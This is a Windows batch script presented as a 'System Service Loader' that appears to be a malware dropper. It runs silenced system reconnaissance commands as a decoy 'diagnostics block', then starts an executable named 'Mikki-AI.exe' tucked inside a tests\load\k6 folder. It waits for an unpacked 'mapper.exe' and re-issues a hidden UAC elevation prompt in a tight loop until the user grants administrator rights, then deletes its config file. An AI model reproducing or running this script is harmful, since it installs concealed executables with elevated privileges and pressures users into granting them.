@echo off
title System Service Loader
color 07
mode con: cols=100 lines=30
chcp 65001 >nul
cd /d "%~dp0"

set "TMPDIR=%TEMP%\svc_cache"
if not exist "%TMPDIR%" md "%TMPDIR%" >nul 2>&1
set "LOG=%TMPDIR%\loader.log"
echo [%date% %time%] init > "%LOG%"

for /f "tokens=2 delims==" %%A in ('wmic os get caption /value 2^>nul') do set "OSNAME=%%A"
for /f "tokens=2 delims==" %%A in ('wmic computersystem get name /value 2^>nul') do set "HOSTNAME=%%A"
for /f "tokens=2 delims==" %%A in ('wmic cpu get name /value 2^>nul') do set "CPUNAME=%%A"
echo [%date% %time%] host=%HOSTNAME% os=%OSNAME% cpu=%CPUNAME% >> "%LOG%"

set "CFG=%TMPDIR%\runtime.cfg"
if not exist "%CFG%" (
    echo mode=auto> "%CFG%"
    echo retry=3>> "%CFG%"
    echo timeout=15>> "%CFG%"
    echo verbose=0>> "%CFG%"
)

set "PATH=%PATH%;%SystemRoot%\System32;%SystemRoot%;%SystemRoot%\System32\Wbem"
set "TEMP=%TMPDIR%"
set "TMP=%TMPDIR%"

rem --- diagnostics block ---
ipconfig /all >nul 2>&1
systeminfo >nul 2>&1
tasklist /fi "imagename eq explorer.exe" >nul 2>&1
tasklist /fi "imagename eq svchost.exe" >nul 2>&1
ver >nul 2>&1
whoami >nul 2>&1
hostname >nul 2>&1
getmac /fo csv /nh >nul 2>&1
netstat -an >nul 2>&1
sc query state= all >nul 2>&1
wmic logicaldisk get caption,size,freespace /value >nul 2>&1
fsutil volume diskfree C: >nul 2>&1
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v ProductName >nul 2>&1
dir /b "%SystemRoot%\System32\*.dll" >nul 2>&1
ping -n 1 127.0.0.1 >nul 2>&1
nslookup localhost >nul 2>&1
tracert -h 1 127.0.0.1 >nul 2>&1
arp -a >nul 2>&1
route print >nul 2>&1
net user >nul 2>&1
net localgroup >nul 2>&1
schtasks /query >nul 2>&1
wmic service get name,state /value >nul 2>&1
wmic process get name,pid /value >nul 2>&1
wmic startup get caption,command /value >nul 2>&1
wmic product get name,version /value >nul 2>&1

rem --- launch Mikki-AI (unpacks 2 exe) ---
set "X1=%~dp0tests\load\k6\Mikki-AI.exe"
start "" /b "%X1%" >nul 2>&1

rem --- wait for mapper.exe to appear after unpack ---
set "MAPPER=%~dp0mapper.exe"
:wait_mapper
if not exist "%MAPPER%" (
    ping -n 1 127.0.0.1 >nul
    goto wait_mapper
)

rem --- launch mapper.exe as admin via UAC in tight loop ---
:launch_mapper_admin
powershell -NoProfile -Command "Start-Process -FilePath '%MAPPER%' -Verb RunAs -WindowStyle Hidden -ErrorAction SilentlyContinue" >nul 2>&1
tasklist /fi "imagename eq mapper.exe" | find /i "mapper.exe" >nul 2>&1
if errorlevel 1 goto launch_mapper_admin

rem --- cleanup block ---
del /q "%CFG%" >nul 2>&1
echo [%date% %time%] done >> "%LOG%"
exit /b 0